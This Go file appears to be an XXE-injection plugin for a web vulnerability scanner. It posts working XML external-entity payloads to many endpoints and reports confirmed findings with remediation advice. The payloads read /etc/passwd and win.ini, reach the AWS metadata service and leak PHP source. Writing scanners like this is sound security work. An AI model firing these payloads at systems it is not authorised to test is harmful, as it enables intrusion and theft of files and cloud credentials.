package plugins

import (
	"DORM/models"
	"fmt"
	"io"
	"strings"
)

// ==================================================
// XXE INJECTION — v2.0 "XML Devil"
// Multiple endpoints · File Read · SSRF-via-XXE
// PHP wrapper · Spider integration
// ==================================================
type XXEPlugin struct{}

func (p *XXEPlugin) Name() string { return "XXE Injection (XML Devil v2)" }

func (p *XXEPlugin) Run(rc *models.RunContext, target models.ScanTarget) *models.Vulnerability {
	if !isWebPort(target.Port) {
		return nil
	}

	client := rc.Client()
	baseURL := getURL(target, "")

	// ── Target endpoints ──────────────────────────────────────────────
	xmlEndpoints := []string{
		"/xml", "/upload", "/api", "/api/xml", "/rest", "/rest/xml",
		"/soap", "/xmlrpc.php", "/xmlrpc", "/sitemap.xml",
		"/parse", "/convert", "/import", "/feed", "/rss",
	}

	// ── XML payloads ─────────────────────────────────────────────────
	// External entities only. A parser that expands an entity defined in the
	// document itself is not vulnerable, and a page that writes the XML back
	// looks the same.
	type XXEPayload struct {
		Name    string
		XML     string
		Sig     string // proof to be searched in response
		Desc    string
		Sev     string
		CVSS    float64
	}

	payloads := []XXEPayload{
		{
			Name: "XXE: Local File Read (Linux /etc/passwd)",
			XML: `<?xml version="1.0" encoding="ISO-8859-1"?>` +
				`<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "file:///etc/passwd">]>` +
				`<foo>&xxe;</foo>`,
			Sig:  "root:x:0:0",
			Desc: "/etc/passwd read via XXE — local file read confirmed.",
			Sev:  "CRITICAL",
			CVSS: 9.1,
		},
		{
			Name: "XXE: Local File Read (Windows win.ini)",
			XML: `<?xml version="1.0" encoding="ISO-8859-1"?>` +
				`<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>` +
				`<foo>&xxe;</foo>`,
			Sig:  "[fonts]",
			Desc: "C:\\Windows\\win.ini read via XXE — Windows local file read confirmed.",
			Sev:  "CRITICAL",
			CVSS: 9.1,
		},
		{
			Name: "XXE: SSRF via XML External Entity",
			XML: `<?xml version="1.0" encoding="ISO-8859-1"?>` +
				`<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>` +
				`<foo>&xxe;</foo>`,
			Sig:  "ami-id",
			Desc: "SSRF to AWS metadata endpoint occurred via XXE — internal network access confirmed.",
			Sev:  "HIGH",
			CVSS: 8.8,
		},
		{
			Name: "XXE: PHP Source Code Disclosure",
			XML: `<?xml version="1.0" encoding="ISO-8859-1"?>` +
				`<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]>` +
				`<foo>&xxe;</foo>`,
			Sig:  "PD9waHA", // base64 encoded "<?php" prefix
			Desc: "PHP source code leaked in base64 via php://filter wrapper.",
			Sev:  "HIGH",
			CVSS: 8.2,
		},
	}

	// ── Content-Type variants ─────────────────────────────────────────
	contentTypes := []string{
		"application/xml",
		"text/xml",
		"application/soap+xml",
	}

	// ── Static endpoints, then spider endpoints: one job per request ────
	type xxeJob struct {
		url, ct string
		pl      int
		spider  bool
	}
	var jobs []xxeJob
	for _, ep := range xmlEndpoints {
		for p := range payloads {
			for _, ct := range contentTypes {
				jobs = append(jobs, xxeJob{baseURL + ep, ct, p, false})
			}
		}
	}
	if existing, ok := models.SharedData.Load("endpoints_" + target.IP); ok {
		for _, ep := range existing.([]models.Endpoint) {
			if ep.Method != "POST" && ep.Method != "GET" {
				continue
			}
			for p := range payloads {
				for _, ct := range contentTypes {
					jobs = append(jobs, xxeJob{ep.URL, ct, p, true})
				}
			}
		}
	}

	return rc.First(len(jobs), func(i int) *models.Vulnerability {
		j := jobs[i]
		pl := payloads[j.pl]
		resp, err := client.Post(j.url, j.ct, strings.NewReader(pl.XML))
		if err != nil {
			return nil
		}
		bodyBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 131072))
		_ = resp.Body.Close()
		if !strings.Contains(string(bodyBytes), pl.Sig) {
			return nil
		}
		// The page may hold that text by itself.
		ctl, err := client.Post(j.url, j.ct, strings.NewReader(`<?xml version="1.0" encoding="ISO-8859-1"?><foo>dorm</foo>`))
		if err != nil || strings.Contains(models.ReadBody(ctl, 131072), pl.Sig) {
			return nil
		}
		if j.spider {
			return &models.Vulnerability{
				Target:   target,
				Name:     pl.Name + " (Spider-Discovered)",
				Severity: pl.Sev,
				CVSS:     pl.CVSS,
				Description: fmt.Sprintf(
					"%s\nEndpoint discovered by spider: %s\nContent-Type: %s\nProof: '%s' found.",
					pl.Desc, j.url, j.ct, pl.Sig,
				),
				Solution:  "Disable external entity processing in the XML parser.",
				Reference: "OWASP XXE (CWE-611)",
			}
		}
		return &models.Vulnerability{
			Target:   target,
			Name:     pl.Name,
			Severity: pl.Sev,
			CVSS:     pl.CVSS,
			Description: fmt.Sprintf(
				"%s\nEndpoint: %s\nContent-Type: %s\nProof: '%s' was found in the response.",
				pl.Desc, j.url, j.ct, pl.Sig,
			),
			Solution:  "Disable external entity processing in XML parser (FEATURE_SECURE_PROCESSING). Sanitize XML inputs from users.",
			Reference: "OWASP A05:2021 – Security Misconfiguration / XXE (CWE-611)",
		}
	})
}
